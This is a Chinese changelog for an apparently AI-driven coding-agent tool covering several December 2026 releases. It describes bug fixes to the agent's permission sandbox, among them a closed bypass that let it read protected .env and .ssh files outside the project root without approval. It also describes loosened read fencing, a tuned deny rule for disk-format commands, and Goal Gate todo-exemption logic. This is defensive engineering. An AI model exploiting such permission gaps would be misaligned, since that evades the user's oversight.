  回归：`FileTree.iconMetrics.test.ts`（源码契约）+ `e2e/treeMetrics.spec.ts`（真实 DOM
  断言行高 23 / 图标 12 / 描边 1.35px）；前端全量 908 passed / 1 skipped，e2e 15 passed。

## [1.0.671] — 2026-12-19

第二轮全面 bug 审计（4 个并行只读子代理广扫 + 主会话逐条按 `文件:行号` 复核，
`docs/bug-audit-2026-12-19-r2.md`）。口径「确定是 bug 才修」：确认并修复 4 项、逐项配
回归测试；6 项存疑/设计取舍只记录不改。当日「Unreleased」段（粘贴修复、Goal Gate 误判、DSH 权限口径——已随 1.0.670 二进制发布但漏进该版发布说明）并入本段，随 1.0.671 发布。

### 修复项

- **A（推荐模式受保护文件读绕过）**：`crates/sinocode-tools/src/executor/impl_core.rs`
  `is_protected_file_hit` 此前只比对 `relative_to_root` 全串/前缀；根外绝对路径回落为
  完整绝对路径后 `.env` / `.ssh/` 永不命中，推荐模式可无审批读取根外受保护文件。
  现归一为 `/` 并拆组件：全串/前缀匹配之外，含 `/` 的受保护项按 `ends_with("/{protected}")`、
  单组件项按组件相等命中（口径同 sandbox `path_matches_protected`）；full 模式仍放行。
  回归：`protected_file_hit_matches_absolute_and_nested_paths`、
  `outside_root_absolute_env_read_still_blocked`（真实 `check_permission` 预检）。
- **B（set_config UNC 路径畸形）**：`gui/src-tauri/src/commands/config.rs` 的
  `project_root` 分支裸剥 `\\?\`，UNC canonicalize 的 `\\?\UNC\server\share` 被剥成
  畸形 `\UNC\server\share`；改调同文件 `strip_verbatim_prefix`（`launch_new_window` 已用）。
  回归：`set_config_project_root_uses_strip_verbatim_prefix` 源码契约。
- **C（定时 dsh 任务回执失真）**：`crates/sinocode-cli/src/slash/dsh.rs`
  `handle_dsh_command` 返回 `()`，`pump.rs` 不检查结果无条件记 `Delivered`，安装失败
  也报「已投递」。现返回 `Result<(), String>`，pump 按 `Ok → Delivered` / `Err → Failed`
  记回执（detail `dsh 命令失败: {e}`），`interactive.rs` select 分支同步改
  `_ = &mut dsh_fut`。回归：`due_dsh_payload_failure_recorded_as_failed_receipt`。
- **D（/compact 待处理时绿色提示缺失）**：`gui/src/components/ChatPanel.tsx` 的
  `hadQueued` 把 `compact-` 状态项当成已有排队指令，压缩挂起期间首条真实排队消息不弹
  绿色提示。现排除 `compact-` 前缀项。回归：`ChatPanel.steer.test.tsx` 新增用例。

### 新增：模型连接测试失败标记与提供商对话框模型管理

- `gui/src/components/ModelTestFailureBadge.tsx` + `gui/src/utils/modelTestStatus.ts`：
  提供商编辑页「测试连接」判定模型不可用后，模型列表该模型名旁显示灰色 X，悬停 200ms
  弹出最近一次测试失败信息与时间（受控 tooltip，portal 挂 body，不被列表 `overflow-y-auto`
  裁剪）；记录存 localStorage（键 `提供商::模型`），直到该模型再次测试成功或从模型列表
  移除时清除。回归：`ModelTestFailureBadge.test.tsx`、`modelTestStatus.test.ts`。
- 连接测试预算 `PROBE_BUDGET_SECS` 60s→30s（`gui/src-tauri/src/commands/config.rs`）：
  流式探测首块即判成功（慢思考不再是失败条件），30s 内无流式响应判不可用（需求口径）。
- 提供商对话框模型列表新增「设为默认」与「移除该模型」按钮（`gui/src/components/Settings.tsx`）。
- TUI 深色主题：思考内容/代码注释色 DarkGray→`MID_GRAY`（#999，`tui/theme.rs`，
  用户反馈偏暗看不清），`tui/selection.rs` 选区前景对比说明同步。

### 修复：粘贴内容中的换行被当成发送（TUI/REPL/GUI，2026-12-19）

- **TUI / WezTerm 贴不进来（错误 1418）**：`tui.rs::read_clipboard` 直接调
  `formats::Unicode.read_clipboard`，它只做 `GetClipboardData`、不先
  `OpenClipboard`，必然返回 1418「线程没有打开的剪贴板」。WezTerm 把 Ctrl+V
  原样送给应用（pwsh/Windows Terminal 由终端自己处理），旧实现因此只报错。
  改走 `clipboard_win::get_clipboard_string()`（内部 OpenClipboard + 10 次重试）。
- **TUI / Windows 终端粘贴**：crossterm 的 Windows 输入走 Win32 控制台 API，
  没有 ANSI 输入解析器，`Event::Paste` 在 Windows 上永远不会出现；WezTerm 等
  终端按 bracketed paste 包裹后整段粘贴会丢失。Windows 不再开启 bracketed
  paste，改由 `PasteBurst` 识别粘贴突发（按键间隔 ≤30ms 的裸 Enter = 粘贴换行），
  粘贴换行走 `handle_pasted_newline` 插入 `\n`，不再逐行发送；Unix 仍走
  `Event::Paste`。
- **REPL / Windows**：rustyline 的 Windows 后端同样没有 bracketed paste。用
  共享的 `PASTE_BURST_WINDOW`（30ms）在 `PasteAwareEnter` 里判断：紧跟渲染刷新
  的 Enter 插换行，人工 Enter 回落默认提交；返回行时剥一个尾换行（与 TUI 同口径）。
- **GUI**：主输入框是 `<textarea>`，粘贴换行由浏览器原生插入、不会触发
  keydown；补回归测试钉住「textarea + 粘贴不发送 + Shift+Enter 不发送」。
- **测试口径**：`unbound_ctrl_combos_do_not_leak_into_input` 排除 Ctrl+V——
  它本来就是粘贴绑定，旧测试因剪贴板读取失败（1418）把它误判成「未绑定」。
- **回归**：`paste_burst_enter_only_converts_fast_bare_enter`、
  `pasted_newline_inserts_line_break_instead_of_sending`、
  `paste_aware_enter_uses_shared_burst_window`、
  `ChatPanel.paste.test.tsx`。

### 修复：Goal Gate 误判 todo 未完成导致重复总结（2026-12-19）

- **根因 1（todo 清单被 merge 改写撑出幽灵副本）**：`todo_write` 的 `merge:true`
  只按逐字相等匹配条目。模型收尾时把「publish.ps1 -WhatIf 核对后发布 1.0.657」
  改写成「publish.ps1 发布 1.0.657（已提交 …）」再 merge，新条目被追加、旧条目
  永远停在 `in_progress`，Goal Gate 因而把已写完的总结判成「todo 未清零」，模型
  只能再跑一轮重写清单 + 重发总结（2026-12-14 14:28 会话：13 项膨胀到 17 项，
  gate 报 12/17）。`review.rs` 的 merge 改为：归一化精确匹配 → 未完成条目按足够
  长的公共前缀保守改写匹配（多候选不猜）→ 下次 merge 顺带去重（状态取最先进者），
  并把条目文字同步为最新措辞。
- **根因 2（门控提示承诺的豁免从未实现）**：强总结门控一直写着「某项确定无需/
  无法完成的，请在最终总结中说明原因」，但代码只数 pending/in_progress 数量，
  从不读取总结。2026-12-16 20:24 会话中 16 项完成 10 项、其余 6 项已在总结第三节
  逐项说明「未实施——原因」，仍被拦截并重复总结。新增确定性判定
  `summary_accounts_for_unfinished_todos`（标题整段 / 编号 `#11`·`P1-1` / 分段
  覆盖 / 分词覆盖），**逐项点名才豁免**；未点名仍按原口径拦截（既有重放夹具
  `todo_incomplete_blocks_summary` 继续覆盖该负向路径）。
- **续写提示加固**：拦截提示明确「只调一次 `todo_write`（建议 `merge:false` 提交
  完整清单）」「未完成项在总结里逐项点名即可」「不要重做已完成的工作、不要重跑
  已通过的验证」，避免拦截后长时间重做与重复验证。
- **回归**：`test_todo_write_merge_rephrased_{in_progress,pending}_updates_in_place`、
  `test_todo_write_merge_does_not_merge_distinct_short_items`、
  `test_todo_write_merge_dedupes_normalized_duplicates`、
  `test_goal_gate_{allows_summary_that_names,blocks_summary_that_ignores}_unfinished_todos`、
  `test_summary_accounts_for_unfinished_todos_naming_rules`，
  以及新重放夹具 `todo_deferred_explained_summary`（2 次请求、无 gate 注入）。
- **入口覆盖（GUI / REPL / TUI）**：GUI 走 `AgentLoop::run`
  （`gui/src-tauri/src/commands/chat.rs`），REPL/TUI 走 `run_turn`
  （`crates/sinocode-cli/src/repl/run.rs`、`tui/engine_adapter.rs`），两条入口最终都进
  `run_inner` 的同一套 Goal Gate 与同一份 todo 同步（`record_tool_outcome` →
  `sync_task_steps_from_todo_write`），前端没有第二套 gate。新增
  `test_run_turn_gate_exempts_summary_naming_unfinished_todos` 钉住 REPL/TUI 入口；
  `cargo check -p sinocode-cli -p sinocode-gui` 通过。GUI 展示层的
  `isTerminalCompletionContent` 只影响「任务完成」卡片显示，不参与是否重跑的判定。

权限与沙箱口径对齐 DSH（`D:\develop\sinocode-ref\deepseek-harness` 的
`dsh-fs-sandbox` / `dsh-tool-fs` / `dsh-sandbox-policy`）：文件沙箱只约束**写入类
mutation**，读取不受项目根围栏；审批只作用于 mutation 与显式扩权。

### 权限口径（参考 DSH `dsh-fs-sandbox` / `dsh-tool-fs`）

- **推荐模式 `read_file` 误弹审批**：文件沙箱只约束写入类 mutation，只读工具
  （`read_file` / `list_directory` / `search_files`）读取不围项目根。旧实现读工具复用写侧
  `resolve_path`，读取项目根外路径返回 `PermissionDenied` → AgentLoop 转审批条
  （2026-12-19 13:15 会话实证：推荐模式 `read_file "/tmp/ws_test.log"` 弹审批）。
  新增 `resolve_read_path`（读取不围栏，保留 NUL/受保护文件底线；写侧仍走 `resolve_path`
  围栏 + 审批），`permission_rejection` 对只读工具跳过沙箱外/遍历审批检查。
- **Windows + Git Bash `/tmp` 跨工具路径不一致**：`run_command` 把 `/tmp/x` 写到
  `%TEMP%\x`，Rust 读路径却解析成当前盘根 `D:\tmp\x`（读不到且触发审批）。`read_file`
  读取时按 Git Bash 语义把 `/tmp/...` 映射到 `%TEMP%`；非工作区缺失路径不再做整盘
  相似文件深搜（避免 20s 超时）。
- **子代理并发与失败反馈**：GUI 不再手抄 Fast1/Normal3/High|Ultra4 并发表（与 core 的
  Normal4/High8/Ultra12 脱节且每轮覆盖共享槽位，造成「回执 4 个、子代理视图只有 3 个」）；
  超槽位时分批回执明示当前并发/等待数；子代理失败原因统一加 `[限流]/[超时]/[鉴权]/[参数]/[取消]`
  分类与下一步建议。
- **工具失败修复**：Windows Git Bash 下 cmd 原生程序 + POSIX 管道混合命令不再误改道
  cmd.exe（`tasklist | grep ...` 报 `'grep' 不是内部或外部命令`）；`format` 字面词
  （echo 文案里的 `format`）不再误判为格式化磁盘硬拒；`run_command` 混合管道与子代理并发
  回归测试已补。

### 验证

- 目标测试：`sinocode-tools` 890 条通过（含受保护文件回归）；`sinocode-cli`
  `repl::pump` 14 + `tui::tests` 248 + `completer` 17 条通过；`sinocode-gui`
  `set_config_project_root_uses_strip_verbatim_prefix`、`strip_verbatim_prefix_restores_unc`
  通过；GUI `npm run typecheck` 通过、`npm run test` 93 文件 / 899 用例通过（另 1
  文件 / 1 用例 skip）；`check-wiring.ps1` 200 条契约 0 失败。

## [1.0.670] — 2026-12-19

全面 bug 审计（5 个并行子代理广扫 + 主会话逐条复核，`docs/bug-audit-2026-12-19.md`
为完整记录）。口径「确定是 bug 才修」：以下 8 项全部确证并修复、逐项配回归测试；
另有 5 项存疑/设计取舍（含 `/fork` 选择器退出态核实后判定非 bug、write_file 后端
一刀切防护因误伤 Editor 保存已撤销）只记录不改。

### 修复项

- **A（凭据热重载失效）**：`crates/sinocode-core/src/credentials.rs` ① 文件指纹只含
  mtime+len，而 `load_keys` 拒载与否取决于 POSIX 权限位：`chmod 600` 只改 ctime
  不改 mtime/len，「按告警收紧权限后同进程仍拒载」。② 告警把八进制 mode 串当十进制
  重格式化，文案错。③ 原子写临时名固定 `credentials.toml.tmp`，多进程并发保存共享
  路径，截断与写入交错后 rename 成正式文件。指纹入 `#[cfg(unix)] mode`、告警改
  `from_str_radix(mode, 8)`、临时名改 `<stem>.toml.tmp-<pid>-<nanos>`（同
  `config.rs`/`session_store`/`jsonl_mirror` 并发修复口径）。
  回归：`insecure_permissions_are_refused` 补「收紧回 600 后立即恢复加载」。
- **B（QQ 凭据不生效）**：`gui/src-tauri/src/secret_store.rs` `SECRET_FIELDS` 已含
  `qq_app_secret`，但 `get_field`/`set_field` 两 match 漏该分支 → QQ 凭据保存丢弃、
  启动回填拿不到。补两臂；回归 `capture_then_hydrate_round_trips` 加断言。
- **C（GUI 热重载抹密钥）**：`gui/src-tauri/src/state.rs` 配置热重载读回的配置已被
  落盘前剥成空串（`strip_secrets_in_value`），直接整体替换内存配置会把密钥抹掉：
  设置页密钥框变空、渠道桥拿空 secret 判定「凭证未变」不重启，桥永久断。写回前先
  `hydrate_secrets`（与启动恢复 `migrate_legacy_and_hydrate` 同口径）。
- **D（图片下发 400）**：`crates/sinocode-tools/src/executor/read_file.rs` 降采样触发
  条件仅 `meta.len() > 3MB`：纯色 12000×12000 PNG 压缩后仅几百 KB，原样下发绕过
  `IMAGE_MAX_DIMENSION(2048)` / `IMAGE_MAX_PIXELS(4M)` 契约，provider 单图边长上限
  直接 400 整轮。触发条件改「体积超限 **或** 解码后超尺寸/像素契约」。
  回归：`read_file_downsamples_small_but_oversized_dimension_image`（4000×3000
  <3MB 夹具仍触发降采样）。
- **E（资源管理器误覆盖）**：`gui/src/components/FileTree.tsx` 新建文件走裸
  `write_file` 后端覆盖语义：同名已有文件被静默截断；invoke 失败只写 console，
  用户看到「点了没反应」。新建前 `list_files` 查重拒绝同名；失败 toast 且对话框
  保持打开；成功后才关闭。
- **F（REPL 导出口径分叉）**：`crates/sinocode-cli/src/slash/session.rs`（REPL
  `/export`）TUI 侧已修旗标识别与扩展名推断，REPL 侧仍是旧 strip_prefix 链：裸写
  `report.json` / `.jsonl` 必写出 Markdown；`--jsonl` 被切成 `--json` + 文档名 `l`。
  重写为纯函数 `parse_export_args`（旗标优先 + 扩展名推断，同 TUI 口径）+ `--jsonl`
  分支 + 写盘前补建父目录；`/help` 文案同步。回归两条新测试。
- **G（UNC 路径畸形）**：`gui/src-tauri/src/commands/config.rs`（`launch_new_window`）
  verbatim 前缀统一剥 `\\?\`：canonicalize 对 UNC 路径返回 `\\?\UNC\server\share`，
  剥完得畸形的 `\UNC\server\share`，落盘/传参/跨窗口查找全错。抽纯函数
  `strip_verbatim_prefix`：`\\?\UNC\…` → `\\…`；回归 `strip_verbatim_prefix_restores_unc`。
- **H（测试陈旧，HEAD 既存）**：`crates/sinocode-core/tests/integration/tools_test.rs:436`
  `lsp` 工具注册进 `ToolCategory::CodeAnalysis`（`registry/mod.rs:2088`，`default()`
  链注册）后该测试仍断言该分类为空，全量测试在此红。断言改为「CodeAnalysis 非空
  且含 lsp」，由本轮全量回归暴露并复跑确认。
- **I（网络失败误报代码错误）**：`crates/sinocode-core/src/post_edit.rs`
  `looks_like_tool_unavailable` 只认 3 种「工具缺失」形态，`npx --no-install prettier`
  在无本地包时仍会访问 registry；代理/网络不可达（实测 `npm error 400 Proxy connect
  error ... ENOBUFS`）时 npx 非零退出且输出不含既有形态 → 被误分类为 `lint_failed`，
  违反模块 R2.3c 契约（「未安装时只应中性跳过，不能误报代码错误」），发布质量门
  实测触发。增补 npm 网络失败形态：`npm error 400` / `npm error network` /
  `ENOTFOUND` / `ECONNREFUSED` / `Proxy connect error`；回归补 3 条断言并全量转绿。

### 权限口径

`crates/sinocode-core/src/harden_permissions.rs`：`.env` 是模块文档化的用户可编辑
分层来源，从 secrets 列表（`harden_secret_file`，POSIX 锁 400 只读）移出，改用
`harden_file_owner_only`（600 可编辑）——旧行为让用户此后无法编辑自己的密钥文件。

## [1.0.669] — 2026-12-18

全面 bug 审计（4 个并行子代理广扫 + 主会话逐条复核，`docs/bug-audit-2026-12-18.md`
为完整记录）。口径「确定是 bug 才修」：以下 7 项全部确证并修复、逐项配回归测试；
另有 8 项存疑/设计取舍（G/H/I/J/L/N/O/P）只记录不改（macOS sandbox 参数因无法在
Linux 开发机验证留待实机确认）。

### 修复项

- **A（GUI 联动失效）**：`gui/src/utils/activeFileLink.ts` 归一化先截末尾斜杠再判盘符，
  `"D:/"` 变 `"D:"` 使 rootKey 失去分隔符，根目录内文件的前缀匹配整体失效。
  盘符根/文件系统根保留尾斜杠；`relativePathUnderRoot` 的 `${rootKey}/` 拼接同步改为
  按 rootKey 是否自带尾斜杠统一（否则拼出 `"d://"` 永不匹配）。
- **C（TUI 安全）**：`/reload` 与 `/config set agent.permission_mode` 重载后只更新显示源
  不写回执行器句柄，UI 显示档位与实际审批档位相反。reload_config 把新 cfg 值写回
  `executor.context().permission_mode`（抽为 `sync_permission_mode_to_executor_handle`）。
- **D（TUI 数据复活）**：会话选择器删除当前会话后不清 `session_id/title`，
  磁盘文件已删 → `persist_session_to` 把清空后的状态当新会话写回。删当前会话时
  同步 `reset_conversation_state()` 清状态。
- **E（TUI 导出）**：`/export --html` 被当文件名写出 `--html.md`；相对路径按进程 cwd
  解析与 `/import`（项目根）分叉。旗标解析抽为纯函数 `parse_export_args` /
  `infer_export_format` / `resolve_export_target_path`，相对目标统一按项目根解析。
- **F（数据丢失）**：CLI `session import` 与 TUI `/import` 用 `.is_ok()` 判「同 ID
  已存在」，文件损坏/IO 失败也被判为「不存在」后整份覆盖。两处改为 `load_existing`
  三态 match，读取失败拒绝导入并提示（不覆盖），与 v1.0.662 护栏口径一致。
- **K（GUI 静默失败）**：`Settings.tsx` `save_provider` invoke 无 try/catch，
  保存失败静默 rejection。补 try/catch：失败 toast + 对话框保持打开。
- **M（日志误导）**：`harden_directory` 聚合子项后恒返回 Hardened/Failed，
  `AlreadySecure` 在目录级不可达，每次启动误报「已加固」。改为无失败且无实际
  变更时返回 `AlreadySecure`（`#[cfg(unix)]`）。

本版同时包含此前已提交但未发布的两项改动：TUI 启动耗时 0.65s → 0.034s（b9b9827a）、
新安装/缺键配置的权限模式默认「推荐」（7ce18924）。

**验证**：`cargo fmt --all` 通过；CLI 回归 11/11、CLI 全量 789 通过 0 失败；
core `harden_*` 13/13（含新增幂等回归）；CI 同参 clippy
（`--workspace --all-targets --exclude sinocode-gui -- -D warnings`）0 error；
`npm run typecheck` + `npm run test` 890 通过 / 1 skipped（含 activeFileLink 6 条、
save_provider 契约）；存疑项与既存告警（`gui/src-tauri/src/lib.rs:1095`
clippy::useless_format，CI 不含 sinocode-gui，不阻塞）见审计文档。

## [Unreleased] — 新安装/缺键配置的权限模式默认落为「推荐」

**问题**：`AgentLoopConfig.permission_mode` 用的是 `#[serde(default)]`，对 `String` 即空串 `""`。
`sinocode config init` 生成的模板此前不含 `permission_mode`，旧版本写出的 `config.toml` 缺该键亦然，
于是新安装读到空串：`AgentLoopConfig::validate()` 直接报错（空串不在 strict/recommended/relaxed/full 枚举内），
GUI「安全与沙箱」四个单选项也因 `"" ?? "recommended"` 不触发而全部不选中。

**修复**：
- `crates/sinocode-core/src/agent/heuristics.rs` 新增 `default_permission_mode()` 返回 `"recommended"`；
  `crates/sinocode-core/src/agent/mod.rs` 将字段改为 `#[serde(default = "default_permission_mode")]`。
- `crates/sinocode-core/src/config.rs` 的 `config init` 模板显式写入 `permission_mode = "recommended"`；
  `apply_legacy_agent_migrations` 把磁盘上已落成空串的值内存迁移为 `recommended` 并 warn。
- 同步刷新 `docs/config-schema.json` / `docs/config-catalog.md` 的字段默认值（由快照测试生成）。
- TUI/REPL 没有独立设置项，权限模式与 GUI 共用同一份 `agent.permission_mode`
  （TUI `/permissions mode` + Shift+Tab、REPL `/permissions mode`，落盘同一 `~/.sinocode/config.toml`），
  因此默认同样落在「推荐」。`runtime::create_executor` 对内存直构的空串再兜一层回退，
  TUI Shift+Tab 遇空档位先回「推荐」而不是跳到 strict。

**验证**：`cargo test -p sinocode-core --lib config::tests` 94 passed（新增缺键默认与空串迁移回归）；
`cargo clippy -p sinocode-core --lib -- -D warnings` 通过；`check-wiring.ps1` 197 契约 0 失败。

## [Unreleased] — TUI 启动耗时 0.65s → 0.034s：权限硬化在 Windows 是纯空转

### 按 Y 确认信任后进入 TUI 慢：92% 耗时花在「不做任何事」的权限探测上

**实测（本次新增 `~/.sinocode/startup-timing.log` 打点）**：

```
[0.000s] cli_entry
[0.609s] runtime_prerequisites_done     ← 0.609s 全在 harden_sinocode_home()
[0.614s] after_startup_confirm
[0.631s] after_plugin_runtime
[0.649s] tui_first_frame
```

**根因**：`harden_permissions::harden_sinocode_home()` 在 Windows 上**不硬化任何东西**
（真 ACL 硬化需要 windows-sys 的 `SetNamedSecurityInfo`，一直未实现），却会对
`~/.sinocode/` 目录做一次 `read_dir`、再对每个文件做 `OpenOptions` 可访问性探测。
本机该目录下有 656 个会话文件加大量 `usage/*.jsonl`，这串探测要 0.43–0.61s，
**100% 花在启动关键路径上却零收益**（返回值只是 `Skipped`）。

**修复**（两处，各管一半）：

1. `crates/sinocode-core/src/harden_permissions.rs`：Windows 分支直接返回
   `HardenResult::Skipped`，不再逐文件探测。真正需要发现「目录不可读」的地方
   （会话读写）本来就会报错，探测失败也只是一条 warn——不值得为它阻塞启动。
   Unix 分支（真 chmod）不变。
2. `crates/sinocode-core/src/lib.rs`：把整个权限硬化挪到**后台线程**。
   加固早 100ms 还是晚 100ms 对安全性没有区别，对用户感知的启动速度却是全部。

**结果**：首帧 0.650s → **0.034s**（快 19 倍）。剩余 34ms 分布：插件运行时 16ms、
TUI 装配与首帧 7ms、其余 <5ms，均已无低垂果实。

**顺带**：`startup_profile` 新增 `report_to_file()`（写 `~/.sinocode/startup-timing.log`），
TUI 首帧时落盘一次——此前只有 `report_to_log()`，而 TUI 模式下日志缓冲常因进程
被强杀而丢失，启动耗时无法复盘。CLI 侧补了 11 个打点（信任确认 / 路由器 /
插件运行时 / 执行器 / MCP / 键位 / 终端 / 装配 / 首帧）。

**验证**：`cargo test -p sinocode-core --lib` 2802 passed（新增
`windows_hardening_skips_instead_of_probing_every_file` 锁住「不再探测」）；
`cargo test -p sinocode-cli --bin sinocode` 779 passed / 1 ignored；
`cargo clippy` 双 crate `-D warnings` 通过；`cargo fmt --all -- --check` 干净；
WSL 下 `cargo check -p sinocode-core` 通过（`cfg(not(windows))` 分支）；
`check-wiring.ps1` 197 契约 0 失败；`preflight.ps1` 12 项全绿。

## [1.0.668] — 2026-12-18

### 复核 DSH 借鉴代码后修复 3 项真实缺陷

**1｜软中断接管后未结算 in-flight（TUI 2 处 + GUI 2 处）**

- 证据：`crates/sinocode-cli/src/tui.rs::stop_generation/finalize_interjections`、
  `gui/src-tauri/src/commands/chat.rs`（残留 steers 转交 E4 队列、`preserve_unconsumed_steers`）
  调用 `take_source_soft_interrupt` 后未调用 `settle_taken`。
- 影响：`take` 会把条目移入 in-flight 并写入持久化快照（`soft_interrupt.rs::persist_soft_interrupts`），
  不结算则重启 `restore_persisted_soft_interrupts` 会把同一条已落历史的插话再注入一次。
- 修复：四处接管点完成后调用 `soft_interrupt::settle_taken(&sid, &leftover, &[])`。

**2｜MCP 资源工具在全局 clients 锁内做网络 await**

- 证据：`crates/sinocode-tools/src/executor/impl_mcp_undo.rs`
  `execute_list_mcp_resources` / `execute_list_mcp_resource_templates` / `execute_read_mcp_resource`
  持有 `clients.lock().await`（`Arc<tokio::sync::Mutex<Vec<SharedMcpClient>>>`）期间 await
  `list_resources_page` / `list_resource_templates_page` / `read_resource`。
- 修复：先克隆客户端列表（Arc 浅拷贝）释放全局锁，再逐服务器请求。

**3｜文件名枚举忽略名单缺 `.sinocode`**

- 证据：`crates/sinocode-tools/src/executor/args_truncate.rs::IGNORED_DIR_NAMES` 未含工具自身产物目录，
  `rg --files --hidden` 在无 `.gitignore` 条目时会列出 `tool-results/`、`cmd-output/`、`background/` 等落盘文件。
- 修复：名单追加 `.sinocode`。

**验证**：`cargo check -p sinocode-tools -p sinocode-cli --all-targets`、
`cargo check -p sinocode-gui --all-targets` 通过；靶向测试
`tui::tests::stop_generation*`（2）/ `tui::tests::finalize_interjections_appends_only_unconsumed_ones`（1）/
GUI `stop_preserves_unconsumed_user_steers_only`（1）/ tools `test_list_mcp_resources_no_clients`、
`test_mcp_resource_tools_reach_clients_path` 通过；`pwsh ./scripts/preflight.ps1` 全绿；发布 v1.0.668。

## [1.0.667] — 2026-12-18

### 修复：持久化格式指纹门禁实红——`session_data` 样本过期 + TUI 收尾修正

**根因（实测，非推测）**：`cargo test -p sinocode-core --test persistence_fingerprint` 失败，
`session_data` 指纹与清单不一致（清单 `25769f8b…` / 实际 `cb9c52c8…`）。清单最近一次刷新是
`b8b3913e`（#11 消息级反馈），此后 `b6dcde3d`（停滞守卫改写）从 `AgentLoopConfig` 删除了
`no_content_timeout_secs` 字段，而该类型内嵌在 `SessionConfig` → `SessionData` 的持久化样本里。
门禁按设计拦截了「形状变了、清单没刷新」——这正是 #15 要防的静默漂移。

**修复与判定**：删除的是配置字段而非条目结构，双向兼容（旧文件多出的键被 serde 忽略；
新文件被旧版本读取时该字段带 `serde(default = ...)` 自动取默认），`SESSION_JSONL_VERSION`
（条目日志交换版本 2）语义不变、不递增；仅以显式刷新更新 `docs/persistence-schema.json`
的 `session_data.sha256`，`schema_version` 保持 2。刷新后门禁 2/2 通过。

**TUI 收尾修正（本轮未提交批次）**：
- 归档段缓存签名补 `hide_thinking` 与主题明暗：此前 `Ctrl+T` / `/theme` 后只有实时段换外观，
  压缩过的归档前缀仍按旧样式渲染（同一屏两种外观）。
- `/fork` 选择器：生成/压缩在途时拒绝打开（避免与后台任务收尾抢历史）；选中**第一条**用户消息时
  改为本地清空 + 正文回填，不再落盘 0 条消息的会话文件（`/resume`/`/sessions` 会按
  `message_count > 0` 过滤掉，成为不可见垃圾）。
- 派生前置校验：空对话拒绝派生；生成中拒绝派生（半轮消息缺 tool 配对）。
- 打断选择器双重滚动：行已在渲染层按 `scroll_top` 跳过，`Paragraph` 不再重复 `scroll`，
  否则光标行被顶出视口（新增 `fork_picker_scrolls_from_scroll_top_without_double_offset` 锁定）。
- `reset_conversation_state` 清 `expanded_cards`/`focused_card`/`local_commands`/`interjections`，
  避免跨会话残留已不存在的卡片焦点与本端回显。
- `/import` 同 ID 已存在时拒绝覆盖（先删再导），不再静默销毁本机同名会话。
- 会话树正文索引加上限（单会话 64 KB 正文、>400 条整份跳过，按字符边界截断），防巨型会话撑爆内存。
- `/reload` 把 `plan_mode` 同步写回工具层句柄（三处同源）；`/theme` 在项目级覆盖时明确提示
  「重启后可能仍按项目级生效」。生成/压缩在途时 `/reload` 拒绝执行。
- HTML 导出：未知角色来源的 `class` 值只保留安全字符，防属性注入。

**验证**：`pwsh ./scripts/preflight.ps1` 12 项全绿（169 s，含 Linux cfg clippy）；
`cargo test -p sinocode-cli --bins tui::` 473 passed；core 靶向
`message_feedback` 6 / `credentials` 8 / `scheduler::` 36 / `soft_interrupt` 22 /
`replay` 2 / `persistence_fingerprint` 2 passed；tools `lsp` 8 / `tool_result_store` 17 /
`executor::tests::part1` 134 passed；`config_schema_snapshot` 2 passed。

## [Unreleased] — TUI 对标 Pi 第二轮：Ctrl+R 历史搜索、HTML 导出、会话树正文索引、fork-at-message

### P1/P2 补齐（承接上一轮 8 项）

**背景**：用户要求继续完成 `docs/tui-pi-gap-analysis.md` 里登记的 P1/P2 项。本轮把
三项 P1 全部落地，P2 中可自动化的一项（会话树正文索引）一并完成；真机投递矩阵
与富内容渲染维持原登记（前者需物理终端，后者已定案不做）。

**改动**：

- **`Ctrl+R` 历史搜索**（`tui/keymap.rs`、`tui.rs`、`tui/render.rs`）：新增
  `TuiAction::HistorySearch` 与 `HistorySearch` 浮层。输入实时过滤输入历史（最新
  优先，大小写不敏感），↑↓ 切换、Enter 填入输入框（可撤销）、Esc/Ctrl+C/Ctrl+G
  还原进入搜索前的草稿；纯函数 `history_matches` 单独可测。
- **`/export` 支持 HTML**（`sinocode-core/src/session_store/mod.rs`）：新增
  `SessionStore::export_html`——独立 HTML 文档、内嵌 CSS（深/浅色自适应）、正文
  HTML 转义、思考与工具调用折进 `<details>`。TUI `/export x.html`、REPL
  `/export --html`、CLI `session export <id> html` 三入口共用。
- **会话树消息正文索引**（`tui/session_tree.rs`、`tui/commands.rs`、`tui.rs`）：
  `/tree` 打开后先出树（不阻塞），再后台按最近 100 个会话建「会话 id → 小写正文」
  索引并经 `AppEvent::SessionTreeMessagesReady` 回填；type-to-search 同时命中
  标题/ID/模型与消息正文，正文命中行标注「· 正文命中」。多词查询要求全部命中。
- **fork-at-message**（`tui.rs`、`tui/commands.rs`、`tui/render.rs`）：`/fork` 无参
  改为打开用户消息选择器（排除注入与本端通知），↑↓/数字/Home/End 选择、Enter
  从该消息**之前**派生新会话并把该消息正文回填输入框；`/fork <标题>` 保留整段
  派生语义。两条路径共用 `spawn_fork_at(&ForkSnapshot)`，不再各写一份落盘逻辑。
- 命令目录与 `/help <命令>` 同步：`/fork` 描述改为「无参从选中消息之前分叉」，
  `/export` 用法补 `.html`，`/help fork` 按 TUI 真实行为重写。

**验证**：`cargo test -p sinocode-cli --bin sinocode` 772 passed / 1 ignored；
`cargo clippy -p sinocode-cli --all-targets -- -D warnings` 与
`cargo clippy -p sinocode-core --all-targets -- -D warnings` 通过；
`cargo fmt --all -- --check` 通过；`cargo test -p sinocode-core --lib` 2801 passed；
`cargo test -p sinocode-gui --lib` 176 passed；`gui && npm run typecheck` 通过；
`pwsh ./scripts/check-wiring.ps1` 197 条契约 0 失败、零引用模块 28/28；
`cargo metadata --locked` 与 `check-docs.ps1` 通过。

## [Unreleased] — TUI 对标 Pi 补齐：选择器搜索/重命名/删除、思考块开关、前向删除、/import、主题持久化

### 对照 Pi `packages/tui` 与 `modes/interactive` 复查后的功能补齐

**背景**：按用户要求对照 Pi 的 TUI 完整功能逐项复查本项目 TUI，只补「日常高频且真实缺失」的能力，不做已登记为「刻意不做」的富内容项（LaTeX / 终端图片 / Mermaid / 完整主题 schema）。完整对比矩阵见 `docs/tui-pi-gap-analysis.md`。

**改动**（`crates/sinocode-cli`）：

- **会话选择器（`/resume`）**：新增 type-to-search（按标题/ID/模型过滤，标题显示命中计数）、`Ctrl+R` 内联重命名（回车落盘；当前会话同步窗口标题）、`Ctrl+D` 内联确认删除（y/回车确认、n/Esc 取消，删完留在选择器）；`Esc` 改为分层退出（先清查询，再按一次关闭）。`SessionPicker` 增加 `visible`/`query`/`prompt` 字段与 `rebuild_visible`/`remove_session`，渲染层按过滤结果重排并显示查询态。
